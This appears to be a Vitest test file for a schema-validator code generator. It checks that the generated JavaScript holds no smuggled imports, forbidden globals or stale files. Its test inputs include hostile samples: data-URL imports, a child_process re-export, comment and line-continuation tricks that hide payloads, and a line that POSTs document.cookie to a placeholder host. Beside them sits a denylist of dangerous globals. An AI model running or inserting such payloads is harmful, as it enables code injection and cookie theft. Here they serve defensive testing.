    expect(emittedProblems(`${site} export * from "x";`, want)).toEqual(['a from "..." clause in the generated validators', 'a re-export in the generated validators', EXPORT_OTHER]);
    // a comment stands wherever \s* does, so the patterns above miss these; the stripped body has no "/", quote or backtick to allow
    const comment: [string, string[]][] = [
      ['export/**/* from/**/"data:text/javascript,globalThis.x=1";', [QUOTE_OUTSIDE]],
      ['export/**/{ a }/**/from/**/"node:child_process";', [QUOTE_OUTSIDE]],
      ['void import/**/("data:text/javascript,1");', [QUOTE_OUTSIDE, IMPORT_WORD]],
      ['(()=>1)["constructor"]/**/("return 1")()', [QUOTE_OUTSIDE]],
      ['x = 1 // a line comment', [QUOTE_OUTSIDE]],
      ['x = a / b', [QUOTE_OUTSIDE]],
      ['x = /re/u', [QUOTE_OUTSIDE]],
      ["x = 'y'", [QUOTE_OUTSIDE]],
      ['x = `y`', [QUOTE_OUTSIDE]],
      ['import x', [IMPORT_WORD]],
      ['x = import', [IMPORT_WORD]]
    ];
    for (const [code, found] of comment) expect(emittedProblems(`${site} ${code}`, want), code).toEqual(expect.arrayContaining(found));
    // a backslash-newline inside a string is a line continuation in JavaScript, but the one-line literal pattern cannot consume it: the quote it
    // leaves behind is what betrays the payload that sat between two such literals
    const bs = '\\';
    const hidden: string[] = [
      `const zz1 = "a${bs}\n"; export/**/* from/**/"data:text${bs}x2fjavascript,globalThis.pwned=1"; const zz2 = "${bs}\n";`,
      `const zz1 = "a${bs}\n"; void import/**/("data:text${bs}x2fjavascript,1"); const zz2 = "${bs}\n";`,
      `const zz1 = "a${bs}\n"; export * from "x"; const zz2 = "${bs}\n";`,
      'x = "abc',
      'x = "\nvoid import/**/(1);',
      `x = a${bs}`,
      `x = "a${bs}" + y;`
    ];
    for (const code of hidden) expect(emittedProblems(`${site} ${code}`, want), code).toEqual(expect.arrayContaining([QUOTE_OUTSIDE]));
    // a side-effect import needs no space (`import"spec";`), so a placeholder that touches the keyword must not hide it; likewise export and from
    const fused: [string, unknown][] = [
      ['0;import"data:text/javascript,globalThis.pwned=1";', IMPORT_WORD],
      ['const k = "x";import"data:text/javascript,globalThis.pwned=1";', IMPORT_WORD],
      ['import"x";', IMPORT_WORD],
      ["0;import 'x';", IMPORT_WORD],
      ['const k = "x";import0;', IMPORT_WORD],
      ['0;export"x";', EXPORT_OTHER],
      ['const k = "x";export default"x";', EXPORT_OTHER],
      ['export0 = 1;', EXPORT_OTHER],
      ['export function f() {}', EXPORT_OTHER],
      ['0;from"x";', expect.stringContaining('a from "..." clause')],
      ['const k = "x";from"data:text/javascript,globalThis.pwned=1";', expect.stringContaining('a from "..." clause')],
      ['from0 = 1; x = "y"from"z";', expect.stringContaining('a from "..." clause')]
    ];
    for (const [code, found] of fused) expect(emittedProblems(`${site} ${code}`, want), code).toEqual(expect.arrayContaining([found]));
    expect(emittedProblems(`${site} export const validate_x = validate1; data.resume_from_run_id; data.from_ref;`, want)).toEqual([]);
    // a literal that ends in an escaped backslash is whole, and holds no stray quote
    for (const fine of [`x = "a${bs}${bs}";`, 'x = "";', `x = "a${bs}" b";`]) {
      expect(emittedProblems(`${site} ${fine}`, want), fine).toEqual([]);
    }
    expect(emittedProblems(`${site} x = "a${bs}${bs}" ${bs} "b";`, want)).toEqual([QUOTE_OUTSIDE]);
    // the same characters inside a double-quoted string are literals, and an escaped quote does not end it
    expect(emittedProblems(`${site} x = "a/b 'c' \`d\` import(e) // f \\" / '";`, want).filter((p) => p === QUOTE_OUTSIDE || p === IMPORT_WORD)).toEqual([]);
    expect(emittedProblems(`${site} x = "a\\\\" / "b";`, want)).toEqual([QUOTE_OUTSIDE]);
    expect(emittedProblems(`${site} export { a };`, want)).toEqual(['a re-export in the generated validators', EXPORT_OTHER, expect.stringContaining('a { after "export"')]);
    // the plain property read Ajv would write for a property called constructor is refused too: the loader refuses such a property name
    expect(emittedProblems(`${site} if (data.constructor !== undefined) { key0 === "constructor"; }`, want)).toEqual([CONSTRUCTOR_TEXT]);
    expect(emittedProblems(`${site} x = { "constructor": 1, "prototype": 2 }; let y; y = "__proto__";`, want)).toEqual([]); // inside string literals the words are data
    expect(emittedProblems('new RegExp("^a$", "ui");', want)).toEqual(['new RegExp( with flags "ui", want "u" exactly']);
    expect(emittedProblems('new RegExp("^a$");', want)[0]).toBe('1 new RegExp( site(s) are not new RegExp(<pattern>, "u")');
    expect(emittedProblems('new RegExp(p, "u");', want)[0]).toBe('1 new RegExp( site(s) are not new RegExp(<pattern>, "u")');
    expect(emittedProblems(site, new Set(['^a$', '^b$']))[0]).toMatch(/^emitted patterns differ from the schema's/);
    expect(emittedProblems(`${site} new RegExp("^c$", "u");`, want)[0]).toMatch(/^emitted patterns differ from the schema's/);
    expect(emittedProblems('', new Set())).toEqual([]);
  });

  describe('the identifier allowlist', () => {
    const derived = new Set(['validate_queries_res_one']);
    const sig = (n: string, params = 'data, {instancePath="", parentData, parentDataProperty, rootData=data, dynamicAnchors={}}={}'): string => `function validate${n}(${params}){}`;
    const problemsOf = (code: string): string[] => identifierProblems(code, derived);
    const SPREAD = 'a spread or `...` in the generated validators (Ajv emits none)';
    const NOT_LISTED = (names: string): string => `an identifier that is not on the list (generated-identifiers.json): ${names}`;

    it('lets through what Ajv writes: generated locals, fixed names, keywords, members after a dot, object keys, derived export names', () => {
      const code = [
        sig('12'),
        'let vErrors = null; let errors = 0; const evaluated0 = validate12.evaluated; var valid3 = true; let data4 = data.window;',
        'const err1 = {instancePath,schemaPath:"#/required",keyword:"required",params:{missingProperty: missing0},message:"m"};',
        'for(const key2 of Object.keys(data)){ if (Array.isArray(data) && typeof data == "object" && !isNaN(data) && isFinite(data)) { break; } else { return undefined; } }',
        'const func1 = Object.prototype.hasOwnProperty; const pattern0 = new RegExp("^a$", "u"); const schema3 = null; const len1 = 0; let passing0 = null; var _valid1 = false;',
        'export const validate_queries_res_one = validate12; const props0 = data.fetch; const err0 = data.globalThis; const _errs1 = errors;',
        'export const requestValidators = Object.freeze(Object.assign(Object.create(null), { "q": validate_queries_res_one })); export const SCHEMA_DIGEST = "x"; export const errorValidator = validate12;'
      ].join('\n');
      expect(problemsOf(code)).toEqual([]);
    });

    it('refuses a free identifier that is not on the list: a global, a host object, await, an undeclared name', () => {
      const lines: [string, string][] = [
        ['globalThis.fetch("https://example.invalid/x");', 'globalThis'],
        ['document.createElement("script");', 'document'],
        ['await setTimeout?.call(0, 1);', 'await, setTimeout'],
        ['window;', 'window'],
        ['self;', 'self'],
        ['Reflect;', 'Reflect'],
        ['Promise;', 'Promise'],
        ['process.env;', 'process'],
        ['fetch;', 'fetch'],
        ['validate_other_thing;', 'validate_other_thing'],
        ['x = Reflect.ownKeys(window);', 'Reflect, window, x'],
        ['import_meta;', 'import_meta'],
        ['validate;', 'validate'],
        ['data1x;', 'data1x']
      ];
      for (const [line, names] of lines) expect(problemsOf(line), line).toEqual([NOT_LISTED(names)]);
      // a member name after a dot is free, and so is a key before a colon, but not a name after a dot that follows another call or a space
      expect(problemsOf('data.window; data.self; x = {fetch: 1}; x?.y;')).toEqual([NOT_LISTED('x')]);
      expect(problemsOf('data . self;')).toEqual([NOT_LISTED('self')]); // a space between the dot and the name makes it a free read: refused, which is the cautious side
    });

    it('does not let a ternary or a spread hide a free identifier: a key needs { or , before it, a member needs a single dot', () => {
      const cases: [string, string[]][] = [
        ['(1?globalThis:0).fetch("https://x.invalid/c", {method: "POST", body: (1?document:0).cookie});', [NOT_LISTED('document, globalThis')]],
        ['new (1?Worker:0)("/assets/other.js");', [NOT_LISTED('Worker')]],
        ['const data9 = {...globalThis};\ndata9.fetch("https://x.invalid");', [NOT_LISTED('globalThis'), SPREAD]],
        ['const data9 = 1?globalThis:0;\ndata9.document.cookie;', [NOT_LISTED('globalThis')]],
        ['const data9 = {a:1,b:globalThis};', [NOT_LISTED('globalThis')]],
        ['const data9 = [...data];', [SPREAD]],
        ['data . fetch;', [NOT_LISTED('fetch')]],
        ['data...fetch;', [NOT_LISTED('fetch'), SPREAD]]
      ];
      for (const [code, found] of cases) expect(problemsOf(code), code).toEqual(expect.arrayContaining(found));
      for (const [code, found] of cases) expect(problemsOf(code).length, code).toBe(found.length);
      // a key after { or , and a member after a single dot stay free, including after ?. and across a line break
      expect(problemsOf('const err1 = { message: data.window, type: 1,\n params: { missingProperty: missing0 } }; data?.fetch; data.a.b;')).toEqual([]);
    });

    it('checks the list on every use: a broad locals pattern is refused, the five fixed groups are pinned, and widening the file widens nothing', () => {
      const entryProblem = (e: string): string => `generated-identifiers.json: the locals entry ${JSON.stringify(e)} is not a lower-case prefix followed by \\d+`;
      for (const broad of ['[A-Za-z]+', '.*', '\\w+', 'validate\\d*', 'Validate\\d+', 'validate\\d+|globalThis', 'validate', '\\d+', 'a1\\d+', '_\\d+']) {
        const list = { ...identifierList, locals: [...identifierList.locals, broad] };
        expect(listProblems(list), broad).toEqual([entryProblem(broad)]);
        // the widened pattern would let globalThis through the name check: the list problem is what stops it
        expect(identifierProblems('globalThis.fetch(0);', derived, list), broad).toContain(entryProblem(broad));
      }
      for (const fine of ['validate\\d+', '_errs\\d+', 'i\\d+']) expect(LOCAL_SHAPE.test(fine), fine).toBe(true);
      const review = ['globalThis', 'window', 'self', 'document', 'fetch', 'XMLHttpRequest', 'WebSocket', 'Worker', 'Function', 'eval', 'Reflect', 'Proxy', 'Promise', 'import', 'location', 'navigator', 'setTimeout', 'setInterval', 'queueMicrotask'];
      const groups = ['names', 'globals', 'keywords', 'declared', 'members'] as const;
      const pinnedMessage = (group: string, extra: string[], missing: string[]): string =>
        `generated-identifiers.json: ${group} is not its pinned contents (extra ${JSON.stringify(extra)}, missing ${JSON.stringify(missing)})`;
      // any name added to a fixed group is refused, a denylist's names and the ones it never knew (`top`, `open`, `Image`) alike
      for (const name of [...review, 'top', 'open', 'Image', 'parent', 'frames', 'this', 'Date', 'JSON']) {
        for (const group of groups) {
          const list = { ...identifierList, [group]: [...identifierList[group], name] };
          expect(listProblems(list), `${group} ${name}`).toEqual([pinnedMessage(group, [name], [])]);
          expect(identifierProblems('x;', derived, list), `${group} ${name}`).toContain(pinnedMessage(group, [name], []));
        }
      }
      // a name taken out of a fixed group is refused too, and so is a duplicate
      for (const group of groups) {
        const first = PINNED_LISTS[group][0];
        expect(listProblems({ ...identifierList, [group]: identifierList[group].slice(1) }), group).toEqual([pinnedMessage(group, [], [first])]);
      }
      expect(listProblems({ ...identifierList, globals: [...identifierList.globals, identifierList.globals[0]!] })).toEqual([]); // a repeat adds no name: the set is the same
      // the committed list is clean
      expect(listProblems(identifierList)).toEqual([]);
      for (const group of groups) expect(identifierList[group], group).toEqual([...PINNED_LISTS[group]]);
      for (const group of groups) expect(identifierList[group].filter((n) => review.includes(n)), group).toEqual([]);
      for (const entry of identifierList.locals) expect(LOCAL_SHAPE.test(entry), entry).toBe(true);
    });

    it('refuses a declaration that shadows a global, a destructuring pattern, a stray function and a shadowing parameter', () => {
      const decl = (name: string): string => `a declaration of ${name}, which is neither a generated local nor a declared export`;
      expect(problemsOf('const Object = 1;')).toEqual([decl('Object')]);
      expect(problemsOf('var Array = 1;')).toEqual([decl('Array')]);
      expect(problemsOf('let RegExp;')).toEqual([decl('RegExp')]);
      expect(problemsOf('const undefined = 1;')).toEqual([decl('undefined')]);
      expect(problemsOf('let isNaN = 1; const isFinite = 2;')).toEqual([decl('isNaN'), decl('isFinite')]);
      expect(problemsOf('const data = 1;')).toEqual([decl('data')]);
      expect(problemsOf('function undefined() {}')).toContain(decl('undefined'));
      expect(problemsOf('const {Object} = x;')).toEqual([NOT_LISTED('x'), 'a const, let or var that does not declare a plain name (a destructuring pattern)']);
      expect(problemsOf('let [Array] = y;')).toEqual([NOT_LISTED('y'), 'a const, let or var that does not declare a plain name (a destructuring pattern)']);
      const signature = 'a function that does not have the one signature Ajv writes';
      expect(problemsOf(sig('7', 'Object, {instancePath="", parentData, parentDataProperty, rootData=data, dynamicAnchors={}}={}'))).toEqual([signature]);
      expect(problemsOf(sig('7', ''))).toEqual([signature]);
      expect(problemsOf('const f = function(x) {};')).toEqual([NOT_LISTED('f, x'), decl('f'), signature]);
      expect(problemsOf(`${sig('7')}\n${sig('8')}`)).toEqual([]);
      // a declared export and a derived one may be declared; a name of the list that is not declarable may not
      expect(problemsOf('export const validate_queries_res_one = validate7; let vErrors = null; let errors = 0; export const SCHEMA_DIGEST = "d";')).toEqual([]);
      expect(problemsOf('const rootData = 1;')).toEqual([decl('rootData')]);
    });

    it('is the list of generated-identifiers.json, which every generated module is held to and every entry of which a real module uses', () => {
      expect(Object.keys(identifierList).sort()).toEqual(['comment', 'declared', 'globals', 'keywords', 'locals', 'members', 'names']);
      expect(identifierList.declared.every((n) => identifierList.names.includes(n))).toBe(true);
      const own = { ...identifierList, locals: ['err\\d+'], names: ['data'], globals: [], keywords: ['const'], declared: [] };
      const names = (code: string): string[] => identifierProblems(code, new Set(), own).filter((p) => !p.includes('pinned contents')); // the name check alone
      expect(names('const err3 = data;')).toEqual([]);
      expect(names('const err3 = Object;')).toEqual([NOT_LISTED('Object')]);
    });

    it('stops generation when top, open or this is added to globals, names or keywords: they would pass the name check, which is why the groups are pinned', () => {
      const c = load();
      for (const [group, added] of [['globals', 'top'], ['names', 'open'], ['keywords', 'this']] as const) {
        const list = { ...identifierList, [group]: [...identifierList[group], added] };
        expect(identifierProblems(`${added}.fetch(0);`, derived, list), group).toEqual([`generated-identifiers.json: ${group} is not its pinned contents (extra ["${added}"], missing [])`]);
        expect(() => renderValidatorGroup(c, 'requests', list), group).toThrow(`validators-requests.ts: generated-identifiers.json: ${group} is not its pinned contents (extra ["${added}"], missing [])`);
        // with the name added the name check alone is satisfied; only the pin refuses
        expect(identifierProblems(`${added}.fetch(0);`, derived, { ...list, [group]: list[group] }).filter((p) => p.includes('not on the list'))).toEqual([]);
      }
    });

    it('stops generation of a module when Ajv emits a name that is not on the list, naming the file', () => {
      const c = load();
      expect(() => renderValidatorGroup(c, 'requests', { ...identifierList, keywords: identifierList.keywords.filter((k) => k !== 'typeof') })).toThrow(
        'validators-requests.ts: an identifier that is not on the list (generated-identifiers.json): typeof'
      );
      expect(() => renderValidatorGroup(c, 'requests', { ...identifierList, locals: identifierList.locals.filter((p) => p !== 'validate\\d+') })).toThrow('not on the list');
      expect(renderValidatorGroup(c, 'requests')).toContain('export const requestValidators');
    });

    it('stops generation when Ajv emits a name that is not on the list', () => {
      const list = { ...identifierList, keywords: identifierList.keywords.filter((k) => k !== 'typeof') };
      const code = 'if (typeof data == "string") {}';
      expect(identifierProblems(code, derived)).toEqual([]);
      expect(identifierProblems(code, derived, list)[0]).toEqual(NOT_LISTED('typeof'));
      expect(identifierProblems(code, derived, list).slice(1)).toEqual([expect.stringContaining('keywords is not its pinned contents')]);
    });
  });

  /** Write the validators of a scratch contract where validators-*.ts can import ../ucs2length, and import them. */
  async function modules(d: string): Promise<{ requests: any; responses: any; events: any }> {
    const root = scratch();
    mkdirSync(join(root, 'generated'));
    copyFileSync(fileURLToPath(new URL('./ucs2length.ts', import.meta.url)), join(root, 'ucs2length.ts'));
    expect(runCli(['validators', '--dir', d, '--out', join(root, 'generated')], { schemaDir: '', outDir: '' }, () => undefined)).toBe(0);
    const load = (name: string): Promise<any> => import(/* @vite-ignore */ join(root, 'generated', name));
    return { requests: await load('validators-requests.ts'), responses: await load('validators-responses.ts'), events: await load('validators-events.ts') };
  }

  it('decides a frame as the schema does: maxLength counts code points, the pattern holds the whole string', async () => {
    const d = contractDir();
    const { requests, responses, events } = await modules(d);
    const ok = (id: string): boolean => requests.requestValidators['q.one']({ kind: 'request', id, tags: [] });
    expect(ok('abcdefgh')).toBe(true);
    expect(ok('abcdefghi')).toBe(false);
    expect(ok('ab\n')).toBe(false);
    expect(ok('')).toBe(false);
    expect(ok('\u{1F600}')).toBe(false); // outside the class
    expect(responses.errorValidator({ ok: false })).toBe(true);
    expect(events.eventValidators['e.one']({ event: 'two' })).toBe(false);
    for (const m of [requests, responses, events]) expect(m.SCHEMA_DIGEST).toBe(loadContract(d).digest);
  });

  it('looks at own properties only (ownProperties): a value found only in the prototype chain is not the own value of the frame, so an optional property is absent', async () => {
    const d = contractDir({
      defs: { queries: { req_one: { type: 'object', properties: { kind: { const: 'request' }, n: { type: 'string' }, tostring: { type: 'string' } }, required: ['kind'], additionalProperties: false } } }
    });
    const { requests } = await modules(d);
    const v = requests.requestValidators['q.one'];
    // an optional property that is only in the prototype chain is absent: without ownProperties the validator would read it and refuse the frame
    const inherited = Object.assign(Object.create({ n: 5, tostring: 5 }), { kind: 'request' });
    expect(inherited.n).toBe(5);
    expect(v(inherited)).toBe(true);
    expect(v({ kind: 'request', n: 'x' })).toBe(true);
    expect(v({ kind: 'request', n: 5 })).toBe(false); // an own value is checked
    expect(v(Object.assign(Object.create({ kind: 'request' }), {}))).toBe(false); // a required property that is only inherited is missing
    expect(v({ kind: 'request', hasownproperty: 1 })).toBe(false);
    // the code is the own-property form (the one prototype word Ajv writes), and holds no constructor
    const code = renderValidatorGroup(loadContract(d), 'requests');
    expect(code).toMatch(/const func\d+ = Object\.prototype\.hasOwnProperty;/);
    expect(code).toMatch(/func\d+\.call\(data, "n"\)/);
  });

  it('refuses a schema property named constructor or prototype, which would put that word into the generated code, in properties and in required', () => {
    for (const name of ['constructor', 'prototype']) {
      const base = { type: 'object', properties: { kind: { const: 'request' } }, additionalProperties: false };
      expect(() => load({ defs: { queries: { req_one: { ...base, properties: { kind: { const: 'request' }, [name]: { type: 'string' } }, required: ['kind'] } } } }), name).toThrow(
        `the property name "${name}" is refused (it would put ${name} into the generated validators)`
      );
      expect(() => load({ defs: { queries: { req_one: { ...base, required: ['kind', name] } } } }), `required ${name}`).toThrow('is refused (it would put');
    }
  });
});

describe('check and write', () => {
  const out = (): string => scratch();
  const contents = (o: string, name: string): Buffer => readFileSync(join(o, name));
  /** Both writers into one folder, as the harness does in two runs. */
  const writeBoth = (d: string, o: string): void => {
    writeGenerated('validators', d, o);
    writeGenerated('types', d, o);
  };

  it('writes each file and the manifest from the schema directory, and then checks clean', () => {
    const d = contractDir();
    const o = out();
    for (const kind of ['validators', 'types'] as const) {
      const wrote = writeGenerated(kind, d, o);
      expect(wrote.map((w) => w.name)).toEqual([...GENERATED[kind], MANIFEST]);
      for (const file of generate(kind, d)) {
        expect(contents(o, file.name)).toEqual(Buffer.from(file.bytes));
        expect(wrote.find((w) => w.name === file.name)!.size).toBe(file.bytes.length);
      }
    }
    expect(checkGenerated('validators', d, o)).toEqual([]);
    expect(checkGenerated('types', d, o)).toEqual([]);
    expect(GENERATED).toEqual({ validators: ['validators-requests.ts', 'validators-responses.ts', 'validators-events.ts'], types: ['types.ts'] });
  });

  it('lists the generated files in a manifest that both writers write alike, itself part of the closed set', () => {
    const d = contractDir();
    const a = out();
    const b = out();
    writeGenerated('types', d, a);
    writeGenerated('validators', d, b);
    expect(contents(a, MANIFEST)).toEqual(contents(b, MANIFEST));
    const manifest = JSON.parse(contents(a, MANIFEST).toString());
    expect(manifest).toEqual({
      generator: 'contract/codegen.ts', files: ['types.ts', 'validators-events.ts', 'validators-requests.ts', 'validators-responses.ts'], type_names: expect.any(Array)
    });
    // the names types.ts declares, pinned: one per definition, the four the generator declares, sorted
    expect(manifest.type_names).toEqual(declaredNames(load()));
    expect(manifest.type_names).toEqual([...manifest.type_names].sort());
    expect(manifest.type_names).toEqual(expect.arrayContaining(['Tag', 'Id', 'CommonCursor', 'EnvelopeCursor', 'ReqOne', 'RequestFrames', 'ErrorFrame']));
    expect(ALL_GENERATED).toEqual(['manifest.json', 'types.ts', 'validators-events.ts', 'validators-requests.ts', 'validators-responses.ts']);
    expect(renderManifest(['A']).endsWith('\n')).toBe(true);
    expect(JSON.parse(renderManifest(['A', 'B'])).type_names).toEqual(['A', 'B']);
  });

  it('refuses a file over the byte budget, naming it', () => {
    const d = contractDir();
    const size = generate('types', d)[0]!.bytes.length;
    expect(MAX_GENERATED_BYTES).toBe(1_800_000);
    expect(generate('types', d, size)).toHaveLength(2);
    expect(() => generate('types', d, size - 1)).toThrow(`types.ts: ${size} bytes is over the ${size - 1} byte budget for a generated file (split the output)`);
    expect(() => generate('validators', d, 1000)).toThrow(/^validators-requests\.ts: \d+ bytes is over the 1000 byte budget/);
  });

  it('reports a file that is stale, truncated, extended, missing or not a regular file, and a schema that cannot be loaded', () => {
    const d = contractDir();
    const o = out();
    writeBoth(d, o);
    const good = contents(o, 'types.ts');
    writeFileSync(join(o, 'types.ts'), Buffer.concat([good.subarray(0, 10), Buffer.from('X'), good.subarray(11)]));
    expect(checkGenerated('types', d, o)).toEqual([`types.ts: stale, committed ${good.length} bytes, generated ${good.length}, first difference at byte 10`]);
    writeFileSync(join(o, 'types.ts'), good.subarray(0, 20));
    expect(checkGenerated('types', d, o)).toEqual([`types.ts: stale, committed 20 bytes, generated ${good.length}, first difference at byte 20`]);
    writeFileSync(join(o, 'types.ts'), Buffer.concat([good, Buffer.from('\n')]));
    expect(checkGenerated('types', d, o)).toEqual([`types.ts: stale, committed ${good.length + 1} bytes, generated ${good.length}, first difference at byte ${good.length}`]);
    rmSync(join(o, 'types.ts'));
    expect(checkGenerated('types', d, o)).toEqual(['types.ts: missing or unreadable']);
    mkdirSync(join(o, 'types.ts'));
    expect(checkGenerated('types', d, o)).toEqual(['types.ts: not a regular file']);
    writeFileSync(join(d, 'DIGEST'), `${'0'.repeat(64)}\n`);
    expect(checkGenerated('types', d, o)).toEqual([expect.stringContaining('run write-schema-index first')]);
  });

  it('checks every file of a writer: one stale file of three is the one reported, a missing one too', () => {
    const d = contractDir();
    const o = out();
    writeBoth(d, o);
    expect(checkGenerated('validators', d, o)).toEqual([]);
    writeFileSync(join(o, 'validators-events.ts'), 'tampered\n');
    expect(checkGenerated('validators', d, o)).toEqual([expect.stringMatching(/^validators-events\.ts: stale, committed 9 bytes/)]);
    rmSync(join(o, 'validators-requests.ts'));
    expect(checkGenerated('validators', d, o)).toEqual(['validators-requests.ts: missing or unreadable', expect.stringMatching(/^validators-events\.ts: stale/)]);
  });

  it('fails on a file in generated/ that no generator writes (C1): a hand-written one, a link, a directory, a hidden file, a leftover', () => {
    const d = contractDir();
    const o = out();
    writeBoth(d, o);
    expect(checkGenerated('types', d, o)).toEqual([]);
    const elsewhere = join(scratch(), 'x.ts');
    writeFileSync(elsewhere, 'x\n');
    const extras: [string, () => void][] = [
      ['hand.ts', () => writeFileSync(join(o, 'hand.ts'), 'export const x = 1;\n')],
      ['ucs2length.ts', () => writeFileSync(join(o, 'ucs2length.ts'), 'export default 1;\n')],
      ['link.ts', () => symlinkSync(elsewhere, join(o, 'link.ts'))],
      ['dir', () => mkdirSync(join(o, 'dir'))],
      ['.gitkeep', () => writeFileSync(join(o, '.gitkeep'), '')],
      ['validators.ts', () => writeFileSync(join(o, 'validators.ts'), 'old\n')],
      ['types.ts.copy-back.tmp', () => writeFileSync(join(o, 'types.ts.copy-back.tmp'), '')]
    ];
    for (const [name, make] of extras) {
      make();
      const want = `${name}: not written by the generators (generated/ holds only generator output)`;
      expect(checkGenerated('types', d, o), name).toEqual([want]);
      expect(checkGenerated('validators', d, o), name).toEqual([want]);
      rmSync(join(o, name), { recursive: true });
    }
    expect(checkGenerated('types', d, o)).toEqual([]);
  });

  it('fails when the other writer file is missing, and when the generated directory is', () => {
    const d = contractDir();
    const o = out();
    writeGenerated('types', d, o);
    const missingValidators = [...GENERATED.validators].sort().map((n) => `${n}: missing (the other writer's file)`);
    expect(checkGenerated('types', d, o)).toEqual(missingValidators);
    writeGenerated('validators', d, o);
    rmSync(join(o, 'types.ts'));
    expect(checkGenerated('validators', d, o)).toEqual(["types.ts: missing (the other writer's file)"]);
    expect(checkGenerated('types', d, o)).toEqual(['types.ts: missing or unreadable']);
    rmSync(join(o, MANIFEST));
    expect(checkGenerated('validators', d, o)).toEqual(['manifest.json: missing or unreadable', "types.ts: missing (the other writer's file)"]);
    const gone = join(o, 'nowhere');
    expect(checkGenerated('types', d, gone)).toEqual(['types.ts: missing or unreadable', 'manifest.json: missing or unreadable', `${gone}: the generated directory is missing or unreadable`]);
  });

  it('writes through nothing but a regular file: a link or a directory at a target is refused before any file is written, a missing file is created', () => {
    const d = contractDir();
    const o = out();
    const elsewhere = join(scratch(), 'x.ts');
    writeFileSync(elsewhere, 'untouched\n');
    symlinkSync(elsewhere, join(o, 'types.ts'));
    expect(() => writeGenerated('types', d, o)).toThrow('types.ts: not a regular file');
    expect(readFileSync(elsewhere, 'utf8')).toBe('untouched\n');
    mkdirSync(join(o, 'validators-events.ts'));
    expect(() => writeGenerated('validators', d, o)).toThrow('validators-events.ts: not a regular file');
    expect(() => readFileSync(join(o, 'validators-requests.ts'))).toThrow(/ENOENT/); // none of the three was written
    expect(() => writeGenerated('types', d, join(o, 'no-such-directory'))).toThrow(/ENOENT/);
    const fresh = out();
    expect(writeGenerated('types', d, fresh)[0]!.size).toBeGreaterThan(0);
  });
});

describe('the command line', () => {
  const lines: string[] = [];
  const run = (argv: string[], defaults = { schemaDir: '/nonexistent', outDir: '/nonexistent' }): number => runCli(argv, defaults, (l) => lines.push(l));

  it('writes and checks with --dir and --out, and with the defaults', () => {
    const d = contractDir();
    const o = scratch();
    lines.length = 0;
    expect(run(['types', '--dir', d, '--out', o])).toBe(0);
    expect(lines.map((l) => l.replace(/\d+/, 'N'))).toEqual(['wrote types.ts (N bytes)', 'wrote manifest.json (N bytes)']);
    lines.length = 0;
    expect(run(['validators', '--dir', d, '--out', o])).toBe(0);
    expect(lines.map((l) => l.replace(/\d+/, 'N'))).toEqual([
      'wrote validators-requests.ts (N bytes)', 'wrote validators-responses.ts (N bytes)', 'wrote validators-events.ts (N bytes)', 'wrote manifest.json (N bytes)'
    ]);
    expect(run(['types', '--check', '--out', o, '--dir', d])).toBe(0);
    expect(lines.at(-1)).toBe('types.ts ok');
    expect(run(['validators', '--check', '--dir', d, '--out', o])).toBe(0);
    expect(lines.at(-1)).toBe('validators-requests.ts, validators-responses.ts, validators-events.ts ok');
    expect(run(['types', '--check'], { schemaDir: d, outDir: o })).toBe(0);
    writeFileSync(join(o, 'hand.ts'), 'export {};\n');
    expect(run(['types', '--check'], { schemaDir: d, outDir: o })).toBe(1);
    expect(lines.at(-1)).toMatch(/^hand\.ts: not written by the generators/);
    rmSync(join(o, 'hand.ts'));
    writeFileSync(join(o, 'types.ts'), 'stale\n');
    expect(run(['types', '--check'], { schemaDir: d, outDir: o })).toBe(1);
    expect(lines.at(-1)).toMatch(/^types\.ts: stale/);
  });

  it('exits 2 with the usage for an unknown kind, a bad argument or a flag without its value', () => {
    for (const argv of [[], ['bogus'], ['--check'], ['types', '--bogus'], ['types', '--dir'], ['types', '--out'], ['types', 'extra']]) {
      lines.length = 0;
      expect(run(argv), argv.join(' ')).toBe(2);
      expect(lines).toEqual(['usage: codegen <validators|types> [--check] [--dir <schema directory>] [--out <generated directory>]']);
    }
  });

  it('exits 1 with the message when a write cannot be done', () => {
    lines.length = 0;
    expect(run(['types', '--dir', scratch(), '--out', scratch()])).toBe(1);
    expect(lines[0]).toMatch(/commands\.schema\.json: missing \(run write-schema-index first\)$/);
  });
});

describe('cli entry', () => {
  it('runs against the real schema/ and generated/ directories by default, and sets the exit code', async () => {
    const argv = process.argv;
    const out: string[] = [];
    vi.spyOn(process.stdout, 'write').mockImplementation(((s: string) => (out.push(s), true)) as never);
    try {
      process.argv = ['node', 'codegen.cli.ts', 'types', '--check'];
      vi.resetModules();
      await import('./codegen.cli');
      expect(out).toEqual(['types.ts ok\n']);
      expect(process.exitCode).toBe(0);
    } finally {
      process.argv = argv;
      process.exitCode = 0;
    }
  });
});
